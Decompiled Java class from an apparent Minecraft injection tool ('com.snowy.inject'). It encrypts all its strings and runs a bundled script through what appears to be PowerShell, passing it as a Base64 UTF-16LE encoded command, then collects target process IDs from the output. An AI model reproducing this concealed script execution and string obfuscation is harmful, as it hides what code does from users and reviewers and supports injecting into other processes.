package com.snowy.inject;

import com.snowy.auth.S;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Base64;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.concurrent.TimeUnit;
import java.util.function.Consumer;

final class MinecraftFinder {
   private MinecraftFinder() {
   }

   static List<String> find(Consumer<String> var0) throws Exception {
      if (!System.getProperty(S.d("ErhyGKC9nCPlllb49pM=", -1776785943), "").startsWith(S.d("b2ni/WIzcJuntrFYPyQ=", 487030538))) {
         throw new IllegalStateException(
            S.d(
               "kIISoc8TCBh2HM11k2q295o4+sb/+ey3kAJcGow9v9M/lNFKM08csoVeK24M/2fHbdOKUjqi61ClxELwMbO97YMBbpmvdfthPyyvS6sswvLaMivGgVGIyjsu3I/gFtkAj+ixMHvkf4zeix9jeZzoDJq+EiUpA82EuGh27VVW",
               -1840621249
            )
         );
      }

      InputStream var2 = MinecraftFinder.class.getResourceAsStream(S.d("U38ZXD1k+nV7yK1BHyH926h1oYBD8ClIX/Ww9HfFrwfz1lrzQ74=", 1889557153));
      if (var2 == null) {
         throw new IOException(
            S.d("NfSzr3eXNe3sXlYlQvbLqbkERKR+6j1V25ZWu5DNnmzdEorOuolWRwi9QoMLZM0roPSL1e8DYrOsyvbL+lUjcHxe0w8ijDzViYDChm1XNHXlxUdMmv2EiTL+AwVlgw==", -119537264)
         );
      }

      String var1;
      try {
         var1 = readAll(var2);
      } finally {
         var2.close();
      }

      String var3 = Base64.getEncoder().encodeToString(var1.getBytes(StandardCharsets.UTF_16LE));
      String var4 = System.getenv(S.d("HsWDVK+nfjsiuml7jsYixaAblJo=", 1432444480))
         + S.d("QewKZL/fVrVoMnVn2YCJOBcHwiydQX3BeuXE64c/9YMZw4HHHENOq5XuNoY2faVZRnolOJ3gmScePuh1tb+WYAC2395xYXBDSO1ypWwoyKY67AlVQF7MB8Axpps7kg==", 132205293);
      Process var5 = new ProcessBuilder(
            var4,
            S.d("oCZlWrJG1aPBeQjT6aZ/CLHLjhg=", 764608150),
            S.d("s2lxTNVyKfbGnKyCWBe7FI0tpzvGByrJajz5lXpM", 2097126875),
            S.d("oHV16DctAv213d6po1B4SPLq4UI8TITb", 1448742018),
            S.d("5kDhpzc3F2/TKMAw", 701397969),
            S.d("X4DXoYH6GZgw2bnOl39UWorTxxhcl6qFoKW3iadD", 1962587225),
            var3
         )
         .redirectErrorStream(true)
         .start();
      final ByteArrayOutputStream var6 = new ByteArrayOutputStream();
      final InputStream var7 = var5.getInputStream();
      Thread var8 = new Thread(new Runnable() {
         @Override
         public void run() {
            try {
               byte[] var1x = new byte[4096];

               int var2x;
               while ((var2x = var7.read(var1x)) != -1) {
                  var6.write(var1x, 0, var2x);
               }
            } catch (IOException var3x) {
            }
         }
      }, S.d("sB8Vo6q5XSVjy5XMVWl6jdqHyzm0cCZsVs6QU9+0sUelI7mTFDJJTw==", -122382593));
      var8.setDaemon(true);
      var8.start();

      try {
         if (!var5.waitFor(20L, TimeUnit.SECONDS)) {
            throw new IOException(
               S.d(
                  "wm3k9YCrmi2VeyYDtdob5BfHfSOFLj47MmC4KYCNIz12t5C5XJ2aFrmZsIFCBbwrFqh3m6v9w3yXj0NBu2qrPJ8WGis5ELuAuNZS3N855m2p4oOtF1SuH1rkOHDX8wufpXboVln1oBQ7uNDCEmx8Q4uwA1E1FP4lNtv7aQp9q6DxUByf",
                  1991741744
               )
            );
         }

         var8.join(2000L);
         LinkedHashSet var9 = new LinkedHashSet();

         for (String var13 : new String(var6.toByteArray(), StandardCharsets.UTF_8).split(S.d("cuX1+A==", -239577851))) {
            if (var13.matches(S.d("GFPXmtPfRRLPIvWjolvJ2lTpTaHDFWiJotLBGZ7f", 928894673))) {
               var9.add(var13.substring(4));
            } else if (var13.startsWith(S.d("8hCg/DZrLGO8uQ==", 1356372102))) {
               var0.accept(var13.substring(5));
            }
         }

         return new ArrayList<>(var9);
      } finally {
         if (var5.isAlive()) {
            var5.destroyForcibly();
         }
      }
   }

   private static String readAll(InputStream var0) throws IOException {
      ByteArrayOutputStream var1 = new ByteArrayOutputStream();
      byte[] var2 = new byte[4096];

      int var3;
      while ((var3 = var0.read(var2)) != -1) {
         var1.write(var2, 0, var3);
      }

      return new String(var1.toByteArray(), StandardCharsets.UTF_8);
   }
}
